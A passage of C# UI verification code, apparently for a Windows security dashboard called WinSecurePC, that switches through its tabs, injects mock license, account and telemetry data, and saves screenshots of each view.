                            TelemetryStatus = new WindowsTelemetryIngestionStatus
                            {
                                TotalSessionIngested = 612,
                                ProcessCreation4688Enabled = true,
                                ProcessCreation4688Status = "ENABLED (Command-Line Audit Active)",
                                DatabaseStatus = new PqcTelemetryDbStatus
                                {
                                    SealedSegmentsCount = 6,
                                    TotalPersistedEvents = 4280,
                                    LatestSegmentChainShort = "9a41e8c02b7f…",
                                    ActiveCipher = "CNG AES-256-GCM + ML-DSA-87"
                                }
                            }
                        });
                        win.SaveRenderedPng(Path.Combine(outDir, "39-settings-alerts-discord-pqc.png"));
                        win.SettingsWorkspace.SwitchSubPage(0);
                    }

                    byte[] overviewPng = win.CaptureFullDashboardPngOnDispatcher("all");
                    if (overviewPng == null || overviewPng.Length < 4096)
                    {
                        throw new InvalidOperationException("4-Screen Full Dashboard Overview capture failed!");
                    }
                    File.WriteAllBytes(Path.Combine(outDir, "41-discord-4screen-dashboard-overview.png"), overviewPng);

                    win.OpenForensicDataTransferHistory();
                    win.InjectForensicTransferShowcaseReport(BuildSampleForensicTransferReport(), true);
                }
                else if (step == 23)
                {
                    if (win.ActiveTabIndex != 5)
                    {
                        throw new InvalidOperationException("Clicking Total Data Transferred button must open Traffic Analysis (tab 5)!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "26-forensic-data-transfer-history.png"));

                    // Simulate Emergency Network Lockdown engaged visual state (Red Top Banner + Green 3D RESUME button) without altering live host firewall
                    showcase.EmergencyLockdownActive = true;
                    showcase.EmergencyLockdownSinceUtcIso = DateTime.UtcNow.AddMinutes(-2).ToString("o");
                    win.SelectTab(0);
                    win.SimulateLiveSnapshotUpdateForVerification(showcase);
                }
                else if (step == 24)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "27-emergency-stop-lockdown-active.png"));
                    showcase.EmergencyLockdownActive = false;
                    showcase.EmergencyLockdownSinceUtcIso = null;
                    win.SimulateLiveSnapshotUpdateForVerification(showcase);
                    win.OpenHeaderInterfacesDropdown();
                }
                else if (step == 25)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "28-header-interfaces-dropdown.png"));
                    win.CloseHeaderInterfacesDropdown();
                    win.SelectTab(2);
                }
                else if (step == 26)
                {
                    win.VerifyBannerFontWhoisCopyAndBrightnessInvariants();
                    // Verify live dimming + independent Top Row brightening without error, then restore 100% defaults
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.DashboardBrightnessPct = 65.0;
                        s.TopBannerBrightnessPct = 125.0;
                        s.MinimizedBannerBrightnessPct = 70.0;
                        s.GreenBrightnessPct = 80.0;
                        s.RedBrightnessPct = 115.0;
                    });
                }
                else if (step == 27)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "30-brightness-dimmed-dashboard-bright-toprow.png"));
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.ResetBrightnessDefaults();
                    });

                    // Activate LLM Page + WARMACHINE Bottom Resource Banner (strictly hidden when ActivateLlm == false, visible when ActivateLlm == true)
                    if (win.LlmWorkspace != null)
                    {
                        win.LlmWorkspace.ApplyOverviewReport(BuildSampleLlmOverviewReport());
                        win.LlmWorkspace.SwitchSubPage(0);
                    }
                    win.InjectWarmachineBannerShowcase(BuildSampleWarmachineBannerTelemetry(), true);
                    win.SelectTab(11);
                }
                else if (step == 28)
                {
                    if (win.WarmachineBottomBanner == null || win.WarmachineBottomBanner.BottomRowElement.Visibility != Visibility.Visible)
                    {
                        throw new InvalidOperationException("WARMACHINE Bottom Resource Banner must be visible when Activate LLM is ON!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "36-llm-director-and-subagents.png"));
                    win.SaveRenderedPng(Path.Combine(outDir, "42-llm-page-warmachine-bottom-banner.png"));

                    string ctxPreviewPath = Environment.GetEnvironmentVariable("WINSECUREPC_CONTEXT_VERIFY_PNG");
                    if (!string.IsNullOrEmpty(ctxPreviewPath))
                    {
                        ForensicContextMenuBuilder.SaveRenderedContextMenuPreviewPng(win, ctxPreviewPath);
                    }
                    if (win.LlmWorkspace != null)
                    {
                        win.LlmWorkspace.SwitchSubPage(1);
                        win.SaveRenderedPng(Path.Combine(outDir, "37-llm-decisions-ledger.png"));
                        win.LlmWorkspace.SwitchSubPage(0);
                    }
                    win.WarmachineBottomBanner.OpenCardForVerification("mem");
                }
                else if (step == 29)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "43-llm-page-warmachine-mem-card.png"));
                    win.WarmachineBottomBanner.OpenCardForVerification("pwr");
                }
                else if (step == 30)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "44-llm-page-warmachine-power-history-card.png"));
                    win.WarmachineBottomBanner.CloseAllPopovers();
                    win.WarmachineBottomBanner.ToggleTemperatureUnit(); // °C -> °F
                    win.WarmachineBottomBanner.ToggleDarkLightMode();   // Dark -> Light
                }
                else if (step == 31)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "45-llm-page-warmachine-light-mode.png"));
                    win.WarmachineBottomBanner.SetPinnedState(false); // Verify unpinned pull-up tag
                    win.SaveRenderedPng(Path.Combine(outDir, "46-llm-page-warmachine-unpinned-tag.png"));

                    // Restore Dark Mode, °C, and Pinned defaults before capturing v5.0.0 Threat Vault & Settings pages
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.IsLightMode = false;
                        s.UseFahrenheitTemp = false;
                        s.LlmBottomBarPinned = true;
                        s.ResetBrightnessDefaults();
                    });
                    win.SetFooterNotice("Kernel WFP Enforcing · CNSA 2.0 Post-Quantum Vault Active · Offline GeoIP Ready.");

                    ThreatVaultOverviewReport sampleTv = BuildSampleV500ThreatVaultOverview();
                    if (win.ThreatVaultWorkspace != null)
                    {
                        win.ThreatVaultWorkspace.ApplyOverviewReport(sampleTv);
                    }
                    if (win.SettingsWorkspace != null)
                    {
                        win.SettingsWorkspace.ApplyThreatVaultSettings(
                            sampleTv.Settings,
                            sampleTv.FileSystemAudit4663Status,
                            sampleTv.FileSystemAudit4663Enabled);
                    }
                    win.SelectTab(12);
                    if (win.ThreatVaultWorkspace != null) win.ThreatVaultWorkspace.SwitchSubPage(0);
                }
                else if (step == 32)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "47-threat-vault-system-boot-baseline.png"));
                    if (win.ThreatVaultWorkspace != null) win.ThreatVaultWorkspace.SwitchSubPage(1);
                }
                else if (step == 33)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "48-threat-vault-tripwires-and-port-traps.png"));
                    if (win.ThreatVaultWorkspace != null) win.ThreatVaultWorkspace.SwitchSubPage(2);
                }
                else if (step == 34)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "49-threat-vault-encrypted-malware-vault.png"));
                    if (win.ThreatVaultWorkspace != null) win.ThreatVaultWorkspace.SwitchSubPage(3);
                }
                else if (step == 35)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "50-threat-vault-5w1h-whitepaper-iocs.png"));
                    win.SelectTab(10);
                    if (win.SettingsWorkspace != null) win.SettingsWorkspace.SwitchSubPage(3);
                }
                else if (step == 36)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "51-settings-threat-vault-and-approvals.png"));
                    if (win.SettingsWorkspace != null) win.SettingsWorkspace.SwitchSubPage(4);
                }
                else if (step == 37)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "52-settings-page-subpage-menu-color-wheel.png"));
                    if (win.SettingsWorkspace != null) win.SettingsWorkspace.SwitchSubPage(0);
                    win.SelectTab(5);
                    if (win.ForensicHeatmapsWorkspace != null)
                    {
                        win.OpenForensicDataTransferHistory();
                        if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 3 && win.ForensicsSubTabButtons[3] != null)
                        {
                            win.ForensicsSubTabButtons[3].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                        }
                        win.ForensicHeatmapsWorkspace.SelectHeatmapMode(0);
                    }
                }
                else if (step == 38)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "32-forensics-heatmap-world-cities.png"));
                    if (win.ForensicHeatmapsWorkspace != null) win.ForensicHeatmapsWorkspace.SelectHeatmapMode(1);
                }
                else if (step == 39)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "33-forensics-heatmap-calendar-hourly.png"));
                    if (win.ForensicHeatmapsWorkspace != null) win.ForensicHeatmapsWorkspace.SelectHeatmapMode(2);
                }
                else if (step == 40)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "34-forensics-heatmap-services-processes.png"));
                    if (win.ForensicHeatmapsWorkspace != null) win.ForensicHeatmapsWorkspace.SelectHeatmapMode(3);
                }
                else if (step == 41)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "35-forensics-heatmap-blueteam-matrix.png"));

                    // Step 42 setup: Licensed ENTERPRISE view in Settings -> License & Annual Renewal (using neutral showcase Machine ID)
                    LicenseStatusSnapshotDto neutralEntLic = new LicenseStatusSnapshotDto
                    {
                        IsLicensed = true,
                        IsExpired = false,
                        StatusCode = "ACTIVE",
                        StatusSummary = "Active ENTERPRISE License · 365 day(s) remaining · ML-DSA-87 Verified",
                        CustomerId = "ACME-SECOPS-2027",
                        TierName = "ENTERPRISE",
                        TierLevel = 3,
                        IssuedUtcDate = "2026-12-15",
                        ExpirationUtcDate = "2027-12-15",
                        DaysRemaining = 365,
                        RequiresAnnualRenewal = true,
                        HardwareFingerprint = "WSPC-HW1-9X4K-7M2P-3R8V-5N6T-2Q9W-8B4C"
                    };
                    win.SyncLicenseEntitlementStateFromSnapshot(neutralEntLic);
                    win.SelectTab(10);
                    if (win.SettingsWorkspace != null) win.SettingsWorkspace.SwitchSubPage(5);
                }
                else if (step == 42)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "53-settings-license-and-annual-renewal.png"));

                    // Verify STANDARD tier strict hiding (only STANDARD tabs, buttons & menus visible; zero 🔒 lock badges)
                    LicenseStatusSnapshotDto neutralStdLic = new LicenseStatusSnapshotDto
                    {
                        IsLicensed = true,
                        IsExpired = false,
                        StatusCode = "ACTIVE",
                        StatusSummary = "Active STANDARD License · 365 day(s) remaining · ML-DSA-87 Verified",
                        CustomerId = "ACME-STD-2027",
                        TierName = "STANDARD",
                        TierLevel = 1,
                        IssuedUtcDate = "2026-12-15",
                        ExpirationUtcDate = "2027-12-15",
                        DaysRemaining = 365,
                        RequiresAnnualRenewal = true,
                        HardwareFingerprint = "WSPC-HW1-9X4K-7M2P-3R8V-5N6T-2Q9W-8B4C"
                    };
                    win.SyncLicenseEntitlementStateFromSnapshot(neutralStdLic);
                    win.SelectTab(0);
                }
                else if (step == 43)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "54-tier-standard-strict-dashboard.png"));
                    ForensicContextMenuBuilder.SaveRenderedContextMenuPreviewPng(win, Path.Combine(outDir, "54c-tier-standard-context-menu.png"));

                    // Switch to Settings -> Page, Sub-Page & Menu Colors under STANDARD tier
                    win.SelectTab(10);
                    if (win.SettingsWorkspace != null) win.SettingsWorkspace.SwitchSubPage(4);
                }
                else if (step == 44)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "54b-tier-standard-settings-strict.png"));

                    // Verify PRO tier strict hiding (Forensics unlocked; Threat Vault & LLM hidden)
                    LicenseStatusSnapshotDto neutralProLic = new LicenseStatusSnapshotDto
                    {
                        IsLicensed = true,
                        IsExpired = false,
                        StatusCode = "ACTIVE",
                        StatusSummary = "Active PRO License · 365 day(s) remaining · ML-DSA-87 Verified",
                        CustomerId = "ACME-PRO-2027",
                        TierName = "PRO",
                        TierLevel = 2,
                        IssuedUtcDate = "2026-12-15",
                        ExpirationUtcDate = "2027-12-15",
                        DaysRemaining = 365,
                        RequiresAnnualRenewal = true,
                        HardwareFingerprint = "WSPC-HW1-9X4K-7M2P-3R8V-5N6T-2Q9W-8B4C"
                    };
                    win.SyncLicenseEntitlementStateFromSnapshot(neutralProLic);
                    win.SelectTab(5);
                }
                else if (step == 45)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "54d-tier-pro-strict-dashboard.png"));

                    // Verify Full-Lock Unlicensed Activation Gate Overlay
                    LicenseStatusSnapshotDto neutralLocked = new LicenseStatusSnapshotDto
                    {
                        IsLicensed = false,
                        IsExpired = false,
                        StatusCode = "UNLICENSED",
                        StatusSummary = "Commercial Post-Quantum license required to unlock WinSecurePC.",
                        TierName = "UNLICENSED",
                        TierLevel = 0,
                        HardwareFingerprint = "WSPC-HW1-9X4K-7M2P-3R8V-5N6T-2Q9W-8B4C"
                    };
                    win.SyncLicenseEntitlementStateFromSnapshot(neutralLocked);
                }
                else if (step == 46)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "55-full-lock-license-activation-gate.png"));

                    // Verify v6.0.0 ENTERPRISE Tier LLM Page with AI Avatar OFF by default
                    LicenseStatusSnapshotDto neutralEntLic = new LicenseStatusSnapshotDto
                    {
                        IsLicensed = true,
                        IsExpired = false,
                        StatusCode = "ACTIVE",
                        StatusSummary = "Active ENTERPRISE License · 365 day(s) remaining · ML-DSA-87 Verified",
                        CustomerId = "ACME-SECOPS-2027",
                        TierName = "ENTERPRISE",
                        TierLevel = 3,
                        IssuedUtcDate = "2026-12-15",
                        ExpirationUtcDate = "2027-12-15",
                        DaysRemaining = 365,
                        RequiresAnnualRenewal = true,
                        HardwareFingerprint = "WSPC-HW1-9X4K-7M2P-3R8V-5N6T-2Q9W-8B4C"
                    };
                    win.SyncLicenseEntitlementStateFromSnapshot(neutralEntLic);
                    if (win.LlmWorkspace != null)
                    {
                        win.LlmWorkspace.ApplyOverviewReport(BuildSampleLlmOverviewReport());
                        win.LlmWorkspace.SwitchSubPage(0);
                    }
                    win.InjectWarmachineBannerShowcase(BuildSampleWarmachineBannerTelemetry(), true);
                    win.SetAiAvatarEnabled(false, false);
                    win.SelectTab(11);
                }
                else if (step == 47)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "56-v6-enterprise-llm-avatar-off-default.png"));

                    // Verify v6.0.0 ENTERPRISE AI Avatar Dock ON — Preset 1: Matrix Face
                    if (win.LlmWorkspace != null) win.LlmWorkspace.SwitchSubPage(1);
                    win.SeedAiAvatarShowcaseForVerifyUi("Local 8B GGUF · 5-Layer Gates");
                    win.SetAiAvatarEnabled(true, false);
                    win.SelectAiAvatarPreset("face", false);
                }
                else if (step == 48)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "57-v6-enterprise-avatar-matrix-face.png"));

                    // Preset 2: Female Matrix Digital Flow Avatar
                    win.SelectAiAvatarPreset("female", false);
                }
                else if (step == 49)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "58-v6-enterprise-avatar-female.png"));

                    // Preset 3: Male Matrix Digital Flow Avatar beside World Country Callouts Map
                    win.SelectAiAvatarPreset("male", false);
                    win.SelectTab(5);
                    win.SwitchTrafficAnalysisSubView(3, false);
                    if (win.ForensicHeatmapsWorkspace != null) win.ForensicHeatmapsWorkspace.SelectHeatmapMode(0);
                }
                else if (step == 50)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "59-v6-enterprise-avatar-male-world-map.png"));

                    // v6.2.1 Main Dashboard (Default = LIVE Active Now, then 24h, Custom Date Range, Resized Auto-Fit) + Honeypot Sandbox showcase
                    win.SetAiAvatarEnabled(false, false);
                    ForensicTransferQueryReport dashTr = BuildSampleForensicTransferReport();
                    ForensicHeatmapReport dashHm = ForensicHeatmapEngine.BuildFromRecords(
                        dashTr,
                        showcase.ActiveConnections,
                        showcase.RecentBlockedEvents,
                        null,
                        showcase.Policy,
                        false);
                    ThreatVaultOverviewReport dashTv = BuildSampleV500ThreatVaultOverview();
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.InjectExecutiveDashboardShowcaseData(showcase, dashTr, dashHm, dashTv, true);
                    if (win.ThreatVaultWorkspace != null)
                    {
                        win.ThreatVaultWorkspace.ApplyOverviewReport(dashTv);
                    }
                    win.SelectTab(13);
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        win.ExecutiveDashboardWorkspace.ResetDashboardToDefaults();
                        win.InjectExecutiveDashboardShowcaseData(showcase, dashTr, dashHm, dashTv, true);
                    }
                }
                else if (step == 51)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "59b-v621-dashboard-live-default.png"));
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        win.ExecutiveDashboardWorkspace.SelectTimeframePresetForUi("24h", null, null, false);
                    }
                }
                else if (step == 52)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "60-v620-dashboard-main-24h.png"));
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        DateTime toUtc = DateTime.UtcNow.Date;
                        DateTime fromUtc = toUtc.AddDays(-13);
                        win.ExecutiveDashboardWorkspace.SelectTimeframePresetForUi("custom", fromUtc, toUtc, false);
                    }
                }
                else if (step == 53)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "61-v620-dashboard-custom-date-range.png"));
                    // Verify Dashboard-only auto-resize when resizing MainWidgetWindow to larger dimensions!
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        win.ExecutiveDashboardWorkspace.SelectTimeframePresetForUi("live", null, null, false);
                    }
                    win.Width = 1840;
                    win.Height = 960;
                    win.UpdateLayout();
                }
                else if (step == 54)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "61b-v621-dashboard-resized-autofit.png"));
                    win.Width = preCloseW > 900 ? preCloseW : 1640;
                    win.Height = preCloseH > 540 ? preCloseH : 880;
                    win.UpdateLayout();
                    win.SelectTab(12);
                    if (win.ThreatVaultWorkspace != null)
                    {
                        win.ThreatVaultWorkspace.SwitchSubPage(4);
                    }
                }
                else if (step == 55)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "62-v620-threat-vault-honeypot-sandbox.png"));
                    if (win.ThreatVaultWorkspace != null)
                    {
                        HoneypotSandboxWindow sbxPop = win.ThreatVaultWorkspace.OpenPopoutSandboxWindow();
                        if (sbxPop != null)
                        {
                            sbxPop.UpdateLayout();
                            int pw = (int)Math.Max(800, Math.Round(sbxPop.ActualWidth > 100 ? sbxPop.ActualWidth : sbxPop.Width));
                            int ph = (int)Math.Max(500, Math.Round(sbxPop.ActualHeight > 100 ? sbxPop.ActualHeight : sbxPop.Height));
                            System.Windows.Media.Imaging.RenderTargetBitmap rtb = new System.Windows.Media.Imaging.RenderTargetBitmap(pw, ph, 96, 96, System.Windows.Media.PixelFormats.Pbgra32);
                            rtb.Render((System.Windows.Media.Visual)sbxPop.Content);
                            System.Windows.Media.Imaging.PngBitmapEncoder enc = new System.Windows.Media.Imaging.PngBitmapEncoder();
                            enc.Frames.Add(System.Windows.Media.Imaging.BitmapFrame.Create(rtb));
                            using (FileStream fs = new FileStream(Path.Combine(outDir, "63-v620-popout-honeypot-sandbox-window.png"), FileMode.Create, FileAccess.Write))
                            {
                                enc.Save(fs);
                            }
                            sbxPop.Close();
                        }
                    }
                    // Step 56 setup: Live Connections table with Edit Columns hiding 2 columns + open Edit Columns popup
                    win.SelectTab(0);
                    System.Windows.Controls.DataGrid liveDg = win.GetActiveTabDataGridForVerify();
                    if (liveDg != null && liveDg.Columns.Count > 9)
                    {
                        string rej;
                        WidgetTheme.SetTableColumnVisible(liveDg, 3, false, true, out rej); // hide Sig
                        WidgetTheme.SetTableColumnVisible(liveDg, 9, false, true, out rej); // hide Zone
                    }
                }
                else if (step == 56)
                {
                    System.Windows.Controls.DataGrid liveDg = win.GetActiveTabDataGridForVerify();
                    System.Windows.Controls.Primitives.Popup editPop = null;
                    if (liveDg != null)
                    {
                        editPop = WidgetTheme.OpenEditColumnsPopup(liveDg, liveDg, null);
                        if (editPop != null && editPop.Child != null)
                        {
                            editPop.Child.Measure(new System.Windows.Size(340, double.PositiveInfinity));
                            editPop.Child.Arrange(new System.Windows.Rect(0, 0, editPop.Child.DesiredSize.Width, editPop.Child.DesiredSize.Height));
                            editPop.Child.UpdateLayout();
                            int popW = Math.Max(260, (int)Math.Ceiling(editPop.Child.DesiredSize.Width));
                            int popH = Math.Max(220, (int)Math.Ceiling(editPop.Child.DesiredSize.Height));
                            System.Windows.Media.Imaging.RenderTargetBitmap popRtb = new System.Windows.Media.Imaging.RenderTargetBitmap(popW, popH, 96, 96, System.Windows.Media.PixelFormats.Pbgra32);
                            popRtb.Render((System.Windows.Media.Visual)editPop.Child);
                            System.Windows.Media.Imaging.PngBitmapEncoder popEnc = new System.Windows.Media.Imaging.PngBitmapEncoder();
                            popEnc.Frames.Add(System.Windows.Media.Imaging.BitmapFrame.Create(popRtb));
                            using (FileStream pfs = new FileStream(Path.Combine(outDir, "64b-v621-edit-columns-popup.png"), FileMode.Create, FileAccess.Write))
                            {
                                popEnc.Save(pfs);
                            }
                            editPop.IsOpen = false;
                        }
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "64-v621-live-table-edit-columns.png"));
                    if (liveDg != null)
                    {
                        WidgetTheme.ShowAllTableColumns(liveDg, true);
                    }

                    // Step 57 setup: Settings -> Page & Menu Colors with custom Tab Banner + Sub-Page shading applied live!
                    UserDisplaySettings.UpdateLiveSurfaceColorFast(delegate(UserDisplaySettings s)
                    {
                        s.SetSurfaceColor("banner.main_tabs", "#38BDF8", 85.0, 26.0, 140.0);
                        s.SetSurfaceColor("sub.settings.colors", "#A855F7", 82.0, 22.0, 135.0);
                    }, false);
                    win.SelectTab(10);
                    if (win.SettingsWorkspace != null)
                    {
                        win.SettingsWorkspace.SwitchSubPage(4);
                    }
                }
                else if (step == 57)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "65-v621-settings-custom-banner-surface-colors.png"));
                    UserDisplaySettings.UpdateLiveSurfaceColorFast(delegate(UserDisplaySettings s)
                    {
                        s.ResetAllSurfaceColorsToDefaults();
                    }, false);

                    // Step 58 setup: Settings -> Accounts & Access Administration Console (neutral RFC 2606 showcase accounts)
                    win.SelectTab(10);
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.SubscriptionAdminWorkspace != null)
                    {
                        List<string> allPermIds = new List<string>();
                        IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
                        for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);

                        SubscriptionAdminOverviewDto mockAdminOv = new SubscriptionAdminOverviewDto
                        {
                            ActiveCaller = new ActiveAccountContextDto
                            {
                                IsAuthenticated = true,
                                SubscriptionId = "SUB-ENTERPRISE-SOC",
                                AccountId = "ACC-01A9F201",
                                Username = "secadmin",
                                DisplayName = "Primary Purchaser (Super Admin)",
                                Role = SubscriptionRoles.SuperAdmin,
                                PlanTierLevel = 3,
                                PlanDisplayName = "Tier 3 — Enterprise",
                                SubscriptionBillingState = "ACTIVE",
                                BillingCycle = "ANNUAL",
                                PaidThroughUtcIso = "2027-12-15T23:59:59Z",
                                CanOpenAdminConsole = true,
                                AllowedPermissionIds = allPermIds
                            },
                            SeatUsage = new SeatUsageSummaryDto
                            {
                                PlanTierLevel = 2,
                                PlanDisplayName = "Tier 2 — Professional (Pro)",
                                ActiveSuperAdmins = 1,
                                MaxSuperAdmins = 1,
                                ActiveAdmins = 1,
                                ReservedAdminInvites = 1,
                                MaxAdmins = 2,
                                ActiveStandardUsers = 3,
                                ReservedStandardUserInvites = 1,
                                MaxStandardUsers = 5,
                                TotalOccupiedAndReservedSeats = 7,
                                MaxTotalSeats = 8,
                                SuspendedAccountsCount = 1,
                                AllowsMultiAccountAdminPanel = true,
                                AllowsInvitations = true
                            },
                            Accounts = new List<SubscriptionAccountRecord>
                            {
                                new SubscriptionAccountRecord { AccountId = "ACC-01A9F201", Username = "secadmin", DisplayName = "Primary Purchaser", Email = "secadmin@corp.example", EmailVerified = true, DiscordRecoveryEnabled = true, LinkedWindowsUsername = @"SECOPS-HOST01\secadmin", Role = SubscriptionRoles.SuperAdmin, Status = "ACTIVE", MfaEnabled = true },
                                new SubscriptionAccountRecord { AccountId = "ACC-02B4C810", Username = "j.delegate", DisplayName = "SOC Shift Lead", Email = "j.delegate@corp.example", EmailVerified = true, DiscordRecoveryEnabled = false, LinkedWindowsUsername = @"SECOPS-HOST01\j.delegate", Role = SubscriptionRoles.Admin, Status = "ACTIVE", MfaEnabled = true },
                                new SubscriptionAccountRecord { AccountId = "ACC-03D1E422", Username = "analyst.alpha", DisplayName = "Tier-1 Analyst", Email = "alpha@corp.example", EmailVerified = true, DiscordRecoveryEnabled = true, LinkedWindowsUsername = @"SECOPS-HOST01\alpha", Role = SubscriptionRoles.StandardUser, Status = "ACTIVE", MfaEnabled = false },
                                new SubscriptionAccountRecord { AccountId = "ACC-04E7F911", Username = "analyst.bravo", DisplayName = "Forensic Reviewer", Email = "bravo@corp.example", EmailVerified = false, DiscordRecoveryEnabled = false, Role = SubscriptionRoles.StandardUser, Status = "ACTIVE", MfaEnabled = false },
                                new SubscriptionAccountRecord { AccountId = "ACC-05F3A004", Username = "auditor.ro", DisplayName = "Compliance Auditor", Email = "auditor@corp.example", EmailVerified = true, Role = SubscriptionRoles.StandardUser, Status = "DISABLED_LOCKOUT", FailedSignInCount = 12, PermanentlyDisabledByBruteForce = true, SuspendedReason = "Permanently disabled after 12 failed attempts" }
                            },
                            PendingInvitations = new List<PendingInvitationRecord>
                            {
                                new PendingInvitationRecord { InvitationId = "INV-8821AF", InvitedUsername = "admin.ops2", InvitedEmail = "ops2@corp.example", AssignedRole = SubscriptionRoles.Admin, Status = "PENDING", ExpiresUtcIso = "2026-12-18T12:00:00Z" },
                                new PendingInvitationRecord { InvitationId = "INV-8822BC", InvitedUsername = "analyst.charlie", InvitedEmail = "charlie@corp.example", AssignedRole = SubscriptionRoles.StandardUser, Status = "PENDING", ExpiresUtcIso = "2026-12-18T12:00:00Z" }
                            },
                            Groups = new List<PermissionGroupRecord>
                            {
                                new PermissionGroupRecord { GroupId = "GRP-SOC-01", Name = "SOC Analysts" },
                                new PermissionGroupRecord { GroupId = "GRP-LLM-02", Name = "LLM Triage Operators" }
                            },
                            InspectedTargetAccountId = "ACC-02B4C810",
                            InspectedTargetDecisions = new List<PermissionDecisionResult>
                            {
                                new PermissionDecisionResult { Allowed = true, PermissionId = PermissionCatalog.PageDashboard, EffectiveDecision = "ALLOW", DecisionSource = "Step 4 · Individual Grant (by SuperAdmin)", PlainExplanation = "Authorized to view Executive Dashboard.", CanDelegate = true },
                                new PermissionDecisionResult { Allowed = true, PermissionId = PermissionCatalog.PageForensicsNetwork, EffectiveDecision = "ALLOW", DecisionSource = "Step 4 · Group Grant (SOC Analysts)", PlainExplanation = "Authorized via SOC Analysts group.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = false, PermissionId = PermissionCatalog.FirewallEmergencyLockdown, EffectiveDecision = "DENY", DecisionSource = "Step 3 · Super Admin Restriction", PlainExplanation = "Restricted by Super Admin DENY lock (cannot be overridden).", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = true, PermissionId = PermissionCatalog.LlmViewAndUse, EffectiveDecision = "ALLOW", DecisionSource = "Step 4 · Individual Grant (by SuperAdmin)", PlainExplanation = "Authorized to view LLM page and run LLM forensic triage.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = true, PermissionId = PermissionCatalog.LlmActivateDeactivate, EffectiveDecision = "ALLOW", DecisionSource = "Step 4 · Individual Grant (by SuperAdmin)", PlainExplanation = "Authorized to toggle Activate LLM without editing provider or API keys.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = true, PermissionId = PermissionCatalog.LlmSelectApprovedModel, EffectiveDecision = "ALLOW", DecisionSource = "Step 4 · Group Grant (LLM Triage Operators)", PlainExplanation = "Authorized to switch among approved models.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = false, PermissionId = PermissionCatalog.LlmChangeProviderEndpoint, EffectiveDecision = "DENY", DecisionSource = "Step 3 · Super Admin Restriction", PlainExplanation = "Provider/endpoint changes locked by Super Admin DENY.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = false, PermissionId = PermissionCatalog.LlmEditConfigPromptsLimits, EffectiveDecision = "DENY", DecisionSource = "Step 5 · Default Deny (No Grant)", PlainExplanation = "No explicit grant for general LLM prompts/limits.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = false, PermissionId = PermissionCatalog.LlmManageApiCredentials, EffectiveDecision = "DENY", DecisionSource = "Step 5 · Default Deny (No Grant)", PlainExplanation = "API credentials & tokens restricted to Super Admin.", CanDelegate = false },
                                new PermissionDecisionResult { Allowed = false, PermissionId = PermissionCatalog.LlmDelegatePermissions, EffectiveDecision = "DENY", DecisionSource = "Step 5 · Default Deny (No Grant)", PlainExplanation = "Cannot delegate LLM capabilities to other accounts.", CanDelegate = false }
                            },
                            AuthorizedAccountsSection = true,
                            AuthorizedPermissionsSection = true,
                            AuthorizedSessionsSection = true,
                            AuthorizedSecuritySection = true,
                            AuthorizedBillingSection = true,
                            AuthorizedAuditSection = true,
                            AuthorizedLoggingSection = true,
                            AuthorizedPlatformOwnerSection = false
                        };
                        win.ApplyActiveAccountContextToUi(mockAdminOv.ActiveCaller);
                        win.SettingsWorkspace.SwitchSubPage(6);
                        win.SettingsWorkspace.SubscriptionAdminWorkspace.ApplyOverview(mockAdminOv);
                        if (win.AdminMainWorkspace != null)
                        {
                            win.AdminMainWorkspace.ApplyOverview(mockAdminOv);
                        }
                    }
                }
                else if (step == 58)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "66-v630-settings-accounts-and-seats.png"));
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.SubscriptionAdminWorkspace != null)
                    {
                        win.SettingsWorkspace.SubscriptionAdminWorkspace.SelectSection(1);
                    }
                }
                else if (step == 59)
                {
